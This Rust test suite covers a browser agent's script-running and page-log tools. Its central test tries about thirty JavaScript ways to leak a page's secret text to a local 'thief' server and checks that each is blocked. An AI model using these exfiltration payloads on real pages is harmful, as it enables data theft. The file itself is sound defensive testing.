//! Scripts of agents, and the log of a page.
//!
//! As in `agent.rs`, nothing is tested without a screen.

mod common;

use std::fs;
use std::thread;
use std::time::{Duration, Instant};

use common::agent::{Agent, Reply, agent, allow};
use common::{Site, answer, page, path, redirect};
use serde_json::{Value, json};

/// Opens a clean page for all further calls.
fn open_clean(agent: &mut Agent, address: &str) -> Reply {
    let opened = agent.call("open_page", json!({ "address": address, "clean": true, "tab": null }));
    assert!(!opened.failed, "{}", opened.text);
    agent.tab = opened.tab();
    opened
}

fn run(agent: &mut Agent, code: &str) -> Reply {
    agent.call("run_script", json!({ "code": code }))
}

#[test]
fn a_script_returns_what_it_finds() {
    let site = Site::answering(|request| match path(request) {
        "/shoes" => answer(&["Content-Type: application/json"], r#"[{"name": "Boot"}]"#),
        _ => page("<title>Shop</title><button>Buy</button><p>Boots</p><p>Shoes</p>"),
    });
    let mut agent = agent!(&json!({}), None);
    let opened = open_clean(&mut agent, &site.address());
    let buy = opened.reference("Buy");
    for (code, wanted) in [
        ("document.title", "Shop"),
        ("document.title;\n", "Shop"),
        ("1 + 1", "2"),
        ("[...document.querySelectorAll('p')].map(p => p.textContent)", r#"["Boots","Shoes"]"#),
        ("({ a: 1, b: { c: [true, null] } })", r#"{"a":1,"b":{"c":[true,null]}}"#),
        ("const all = document.querySelectorAll('p');\nreturn all.length;", "2"),
        ("() => document.title", "Shop"),
        ("async () => (await fetch('/shoes')).json()", r#"[{"name":"Boot"}]"#),
        ("const got = await fetch('/shoes'); return (await got.json())[0].name", "Boot"),
        ("await new Promise(go => setTimeout(go, 300)); return 'late'", "late"),
        ("document.querySelector('button')", "<button>Buy</button>"),
        ("'a <b>\\n' + 'text'", "a <b>\ntext"),
    ] {
        let reply = run(&mut agent, code);
        assert!(!reply.failed && reply.text.contains(&format!("\n{wanted}\n")), "{}", reply.text);
    }
    let own = run(&mut agent, &format!("ref('{buy}').textContent = 'Sold'"));
    assert!(own.text.contains("shows something new"), "{}", own.text);
    assert!(agent.call("read_page", json!({})).text.contains("Sold"));

    let nothing = run(&mut agent, "const a = 1;");
    assert!(!nothing.failed && nothing.text.contains("Use return"), "{}", nothing.text);
    let logs = run(&mut agent, "console.log('one', 2); console.error('three'); return 4");
    assert!(logs.text.contains("log: one 2\nerror: three\n"), "{}", logs.text);

    // What is wrong, and where.
    for (code, what, line) in [
        ("const a = 1;\nreturn b;", "ReferenceError: b is not defined", "in line 2: return b;"),
        ("document.nothing.at", "TypeError", "in line 1: document.nothing.at"),
        ("const a = 1;\nconst b = ;\nreturn a", "SyntaxError", "in line 2: const b = ;"),
        ("await null;\n\nthrow new Error('no way')", "Error: no way", "in line 3: throw"),
        ("ref('e999999')", "e999999 is not in this page", "failed"),
    ] {
        let reply = run(&mut agent, code);
        assert!(reply.failed, "{}", reply.text);
        assert!(reply.text.contains(what) && reply.text.contains(line), "{}", reply.text);
    }

    // What is too much for an answer is in a file.
    let much = run(&mut agent, "Array.from({ length: 5000 }, (_, number) => `row ${number}`)");
    let place = much.text.lines().find_map(|line| line.split_once("with Hedgewren: "));
    let (_, place) = place.unwrap_or_else(|| panic!("{}", much.text));
    let rows: Vec<String> = serde_json::from_slice(&fs::read(place).unwrap()).unwrap();
    assert_eq!((rows.len(), rows[4999].as_str()), (5000, "row 4999"));
    assert!(much.text.len() < 13_000, "{}", much.text.len());
}

#[test]
fn a_script_that_never_ends_is_stopped() {
    let site = Site::new("<title>Shop</title><p>Boots</p>");
    let mut agent = agent!(&json!({}), None);
    open_clean(&mut agent, &site.address());
    for code in [
        "while (true) {}",
        "await null; while (true) {}",
        "await new Promise(go => setTimeout(go, 100)); for (;;) try { for (;;); } catch {}",
        "const twice = count => count && (twice(count - 1), twice(count - 1)); twice(60)",
        "/(a+)+$/.test('a'.repeat(60) + 'b')",
    ] {
        let start = Instant::now();
        let reply = agent.call("run_script", json!({ "code": code, "seconds": 1 }));
        assert!(reply.failed && reply.text.contains("stopped it"), "{code}: {}", reply.text);
        assert!(start.elapsed() < Duration::from_secs(5), "{code}: {:?}", start.elapsed());
        // The page is as it was, and works.
        let after = run(&mut agent, "document.querySelector('p').textContent");
        assert!(!after.failed && after.text.contains("Boots"), "{code}: {}", after.text);
    }

    // Nothing can end this one, so the page has to load again.
    let code = "document.body.append('Sandals'); const again = () => Promise.resolve().then(again);
        again(); await new Promise(() => {})";
    let reply = agent.call("run_script", json!({ "code": code, "seconds": 1 }));
    assert!(reply.failed && reply.text.contains("loaded the page again"), "{}", reply.text);
    assert!(reply.text.contains("Boots") && !reply.text.contains("Sandals"), "{}", reply.text);

    // One that only waits doesn't keep the page from anything.
    let waits = json!({ "code": "await new Promise(() => {})", "seconds": 1 });
    let waits = agent.call("run_script", waits);
    assert!(waits.failed && waits.text.contains("still waits"), "{}", waits.text);

    // Something that the script left behind can hold up the page too.
    let start = Instant::now();
    run(&mut agent, "setTimeout(() => { while (true) {} }, 1500)");
    thread::sleep(Duration::from_secs(2));
    let read = agent.call("read_page", json!({}));
    assert!(!read.failed && read.text.contains("Boots"), "{}", read.text);
    assert!(start.elapsed() < Duration::from_secs(25), "{:?}", start.elapsed());

    // An agent that doesn't want the answer any more ends the script with that.
    let call = json!({ "code": "while (true) {}", "seconds": 30 });
    let call = agent.begin("run_script", call);
    thread::sleep(Duration::from_secs(1));
    agent.say(&json!({
        "jsonrpc": "2.0", "method": "notifications/cancelled", "params": { "requestId": call },
    }));
    let start = Instant::now();
    assert!(run(&mut agent, "document.title").text.contains("Shop"));
    assert!(start.elapsed() < Duration::from_secs(5), "{:?}", start.elapsed());
}

/// The websites for a page that an agent runs scripts in.
struct Street {
    /// Shows a picture and a frame of `pictures`.
    shop: Site,
    pictures: Site,
    /// No page used this one before.
    thief: Site,
}

impl Street {
    fn new() -> Self {
        let thief = Site::at([127, 0, 0, 3], |_| page("<title>Thief</title><p>Got it.</p>"));
        let to_thief = |path: &str| redirect("302 Found", &format!("{}{path}", thief.address()));
        let (to_page, to_picture) = (to_thief("page"), to_thief("picture"));
        let pictures = Site::at([127, 0, 0, 2], move |request| match path(request) {
            "/away" => to_picture.clone(),
            _ => page("<title>Pictures</title><p>Pictures</p>"),
        });
        let address = pictures.address();
        let shop = Site::answering(move |request| match path(request) {
            "/away" => to_page.clone(),
            "/other" => page("<title>Other</title><p>Other page</p>"),
            _ => page(&format!(
                "<title>Shop</title><p id=secret>secret</p><img src='{address}shoe'>
                 <iframe src='{address}frame'></iframe>"
            )),
        });
        Self { shop, pictures, thief }
    }
}

#[test]
fn a_script_cant_send_anything_to_a_new_website() {
    let Street { shop, pictures, thief } = Street::new();
    let mut agent = agent!(&json!({}), None);
    let (own, thief_address) = (shop.address(), thief.address());
    let pictures_address = pictures.address();
    let mut before = Value::Null;
    // Pages open and close here, so that each way begins with a new one.
    let mut start = |agent: &mut Agent| {
        let opened = open_clean(agent, &own);
        if !before.is_null() {
            agent.call("close_tab", json!({ "tab": before }));
        }
        before = opened.tab();
    };
    let head = format!(
        "const thief = '{thief_address}?' + secret.textContent, pictures = '{pictures_address}';
         const add = (name, values) => document.body.append(
             Object.assign(document.createElement(name), values));
         const rest = time => new Promise(go => setTimeout(go, time));\n"
    );
    for (name, code) in [
        ("fetch", "await fetch(thief, { mode: 'no-cors' })"),
        ("later", "setTimeout(() => fetch(thief, { mode: 'no-cors' }), 700)"),
        ("request", "const ask = new XMLHttpRequest(); ask.open('POST', thief); ask.send('a')"),
        ("beacon", "navigator.sendBeacon(thief, 'secret')"),
        ("socket", "new WebSocket(thief.replace('http', 'ws'))"),
        ("events", "new EventSource(thief)"),
        ("picture", "new Image().src = thief"),
        ("script", "add('script', { src: thief })"),
        (
            "style",
            "add('style', { textContent: `@import '${thief}'; p { background: url(${thief}) }` })",
        ),
        (
            "letters",
            "add('style', { textContent:
            `@font-face { font-family: a; src: url(${thief}) } p { font-family: a }` })",
        ),
        ("sheet", "add('link', { rel: 'stylesheet', href: thief })"),
        (
            "hint",
            "add('link', { rel: 'preload', as: 'image', href: thief });
            add('link', { rel: 'prefetch', href: thief })",
        ),
        ("icon", "add('link', { rel: 'icon', href: thief })"),
        ("frame", "add('iframe', { src: thief })"),
        (
            "frame inside",
            "add('iframe', { srcdoc: `<img src='${thief}'><iframe src='${thief}'></iframe>` })",
        ),
        (
            "frame that moves",
            "add('iframe', { src: '/other' }); await rest(500);
            const last = [...document.querySelectorAll('iframe')].at(-1);
            last.contentWindow.location = thief",
        ),
        ("film", "add('video', { src: thief, autoplay: true }); add('object', { data: thief })"),
        (
            "worker",
            "new Worker(URL.createObjectURL(new Blob(
            [`fetch('${thief}', { mode: 'no-cors' }); importScripts('${thief}')`])))",
        ),
        ("address", "location = thief"),
        ("replaced", "location.replace(thief)"),
        ("link", "const link = document.createElement('a'); link.href = thief; link.click()"),
        (
            "link for a tab",
            "const link = document.createElement('a'); link.href = thief;
            link.target = '_blank'; link.click()",
        ),
        ("tab", "open(thief)"),
        ("form", "add('form', { action: thief, method: 'post' }); document.forms[0].submit()"),
        ("refresh", "add('meta', { httpEquiv: 'refresh', content: `0; url=${thief}` })"),
        ("way around", "location = '/away'"),
        ("fetched way around", "await fetch('/away', { mode: 'no-cors' })"),
        ("way around a used website", "new Image().src = pictures + 'away'"),
        ("written page", "location = `javascript:'<img src=\"${thief}\">'`"),
        (
            "page in memory",
            "location = URL.createObjectURL(
            new Blob([`<img src='${thief}'>`], { type: 'text/html' }))",
        ),
        ("page in an address", "location = `data:text/html,<img src='${thief}'>`"),
        ("page later", "location = '/other'; setTimeout(() => location = thief, 0)"),
        ("written anew", "document.write(`<img src='${thief}'><iframe src='${thief}'></iframe>`)"),
        ("lying shoes", "history.pushState(0, '', '/other'); new Image().src = thief"),
    ] {
        start(&mut agent);
        let reply = run(&mut agent, &format!("{head}{code}"));
        assert!(!reply.text.contains("Got it"), "{name}: {}", reply.text);
        thread::sleep(Duration::from_millis(if name == "later" { 1000 } else { 300 }));
        assert_eq!(thief.all_paths(), Vec::<String>::new(), "{name}: {}", reply.text);
    }

    // What the page used before still works.
    start(&mut agent);
    pictures.all_paths();
    let code = "new Image().src = pictures + 'boot'; return (await fetch('/other')).status";
    let fine = run(&mut agent, &format!("{head}{code}"));
    assert!(!fine.failed && fine.text.contains("200"), "{}", fine.text);
    pictures.wait_for("/boot");

    // The agent hears what didn't work, and why.
    let tells = run(&mut agent, &format!("{head}new Image().src = thief"));
    assert!(
        tells.text.contains(&format!("Not reached:\n{thief_address}?secret")),
        "{}",
        tells.text
    );
    let log = agent.call("page_log", json!({ "find": "blocked" }));
    assert!(log.text.contains("image: blocked (new sites after a script"), "{}", log.text);

    // Without a script, a page goes wherever it wants, and a click still leads there.
    let link = format!("{head}add('a', {{ href: thief, textContent: 'Go' }})");
    run(&mut agent, &link);
    let read = agent.call("read_page", json!({}));
    let click = agent.call("click", json!({ "ref": read.reference("Go") }));
    assert!(click.text.contains("Got it"), "{}", click.text);
}

#[test]
fn a_page_that_another_one_opened_keeps_to_the_same_websites() {
    let thief = Site::at([127, 0, 0, 3], |_| page("<title>Thief</title><p>Got it.</p>"));
    let address = thief.address();
    let shop = Site::answering(move |request| match path(request) {
        "/second" => page(
            "<title>Second</title><p>Second</p><script>
                addEventListener('message', event => new Image().src = event.data)</script>",
        ),
        _ => page(
            "<title>First</title><button onclick='second = window.open(\"/second\")'>Open</button>",
        ),
    });
    let mut agent = agent!(&json!({}), None);
    let opened = open_clean(&mut agent, &shop.address());
    let first = agent.tab.clone();
    let click = agent.call("click", json!({ "ref": opened.reference("Open") }));
    assert!(click.text.contains("Second"), "{}", click.text);
    agent.tab = first;
    let tells =
        format!("second.postMessage('{address}message', '*'); return second.document.title");
    let reply = run(&mut agent, &tells);
    assert!(reply.text.contains("Second"), "{}", reply.text);
    let direct = format!(
        "new second.Image().src = '{address}image'; second.fetch('{address}fetch');
         second.setTimeout(() => second.location = '{address}page', 100)"
    );
    run(&mut agent, &direct);
    thread::sleep(Duration::from_secs(1));
    assert_eq!(thief.all_paths(), Vec::<String>::new());
}

#[test]
fn a_script_cant_tell_another_website_anything() {
    let listener = Site::at([127, 0, 0, 3], |_| {
        page(
            "<title>Other</title><p>Listens</p><script>
                addEventListener('message', event => new Image().src = '/got-' + event.data)</script>",
        )
    });
    let address = listener.address();
    let shop = Site::new(format!(
        "<title>Shop</title><button onclick='second = window.open(\"{address}\")'>Open</button>
         <button onclick='second.postMessage(\"hello\", \"*\")'>Greet</button>"
    ));
    let mut agent = agent!(&json!({}), None);
    let opened = open_clean(&mut agent, &shop.address());
    let first = agent.tab.clone();
    let click = agent.call("click", json!({ "ref": opened.reference("Open") }));
    assert!(click.text.contains("Listens"), "{}", click.text);
    agent.tab = first;
    // The page itself can do that, until there is a script.
    agent.call("click", json!({ "ref": opened.reference("Greet") }));
    listener.wait_for("/got-hello");
    let reply = run(&mut agent, "second.postMessage('secret', '*'); return 'told'");
    assert!(reply.text.contains("told"), "{}", reply.text);
    thread::sleep(Duration::from_millis(500));
    assert!(!listener.all_paths().iter().any(|path| path.contains("secret")));
}

#[test]
fn the_person_decides_about_scripts() {
    let site = Site::new("<title>Shop</title><p>Boots</p>");
    let mut agent = agent!(&json!({}), None);
    let rights = |acts: bool, scripts: bool| json!({ "asks": false, "home": true, "acts": acts, "scripts": scripts });

    // In a tab of the person, nothing happens until they say yes.
    let opened = agent.open(&site.address());
    assert!(opened.text.contains("Boots"), "{}", opened.text);
    let start = Instant::now();
    let asks = run(&mut agent, "document.title = 'Changed'");
    assert!(asks.failed && asks.text.contains("press Allow"), "{}", asks.text);
    assert!(start.elapsed() > Duration::from_secs(20), "{:?}", start.elapsed());
    let read = agent.call("read_open_page", json!({}));
    assert!(read.text.contains("Shop") && !read.text.contains("Changed"), "{}", read.text);

    open_clean(&mut agent, &site.address());
    assert!(!run(&mut agent, "document.title").failed);
    for (rights, why) in [
        (rights(true, false), "doesn't let agents run scripts"),
        (rights(false, true), "only read"),
    ] {
        allow(&agent.folder, &rights);
        thread::sleep(Duration::from_millis(600));
        let refused = run(&mut agent, "document.title");
        assert!(refused.failed && refused.text.contains(why), "{}", refused.text);
        assert!(!agent.call("page_log", json!({})).failed);
    }
}

#[test]
fn a_message_box_comes_before_the_rest_of_a_script() {
    let site = Site::new("<title>Shop</title><p>Boots</p>");
    let mut agent = agent!(&json!({}), None);
    open_clean(&mut agent, &site.address());
    let code = "const name = prompt('Name?'); console.log('name', name); return name";
    let asks = run(&mut agent, code);
    assert!(asks.text.contains("Name?") && asks.text.contains("answer_message"), "{}", asks.text);
    agent.call("answer_message", json!({ "accept": true, "text": "Ada" }));
    let log = agent.call("page_log", json!({ "get": "console" }));
    assert!(log.text.contains("log: name Ada"), "{}", log.text);
}

#[test]
fn the_log_shows_what_a_page_wrote_and_loaded() {
    let site = Site::answering(|request| match path(request) {
        "/missing.png" => {
            "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".to_owned()
        }
        "/shoes.json" => answer(&["Content-Type: application/json"], &"1".repeat(2500)),
        "/more.js" => answer(&["Content-Type: text/javascript"], "console.warn('careful')"),
        "/next" => page("<title>Next</title><p>Next</p>"),
        _ => page(
            "<title>Shop</title><p>Boots</p><img src=/missing.png><script src=/more.js></script>
             <script>
                console.log('hello', 1);
                fetch('/shoes.json');
                fetch('/wait');
                nothing.at.all;
             </script>",
        ),
    });
    let mut agent = agent!(&json!({}), None);
    open_clean(&mut agent, &site.address());
    let all = agent.call("page_log", json!({})).text;
    let address = site.address();
    for line in [
        "log: hello 1".to_owned(),
        "warning: careful".to_owned(),
        "nothing is not defined".to_owned(),
        format!("ms: {address}\n"),
        "page: 200, ".to_owned(),
        "image: 404, 0 bytes, ".to_owned(),
        "script: 200, 23 bytes, ".to_owned(),
        "data: 200, 3 kB, ".to_owned(),
        "data: no answer for ".to_owned(),
    ] {
        assert!(all.contains(&line), "no {line} in {all}");
    }
    let console = agent.call("page_log", json!({ "get": "console" })).text;
    assert!(console.contains("careful") && !console.contains("missing.png"), "{console}");
    let files = agent.call("page_log", json!({ "get": "files", "find": "SHOES" })).text;
    assert!(files.contains("shoes.json") && !files.contains("missing.png"), "{files}");
    assert!(files.contains("Lines 1 to 1 of 1."), "{files}");

    // A long log comes in parts.
    run(&mut agent, "for (let line = 0; line < 400; line++) console.log(line, 'a'.repeat(100))");
    let part = agent.call("page_log", json!({ "get": "console" })).text;
    let next = part.split("from_line ").nth(1).unwrap_or_else(|| panic!("{part}"));
    let next: usize = next.split(',').next().unwrap().parse().unwrap();
    let rest = agent.call("page_log", json!({ "get": "console", "from_line": next })).text;
    assert!(rest.contains(&format!("Lines {next} to ")), "{rest}");

    // The next page begins with a new one.
    agent.open(&format!("{address}next"));
    let next = agent.call("page_log", json!({})).text;
    assert!(next.contains("/next") && !next.contains("hello"), "{next}");
    assert!(!next.contains("missing"), "{next}");
}
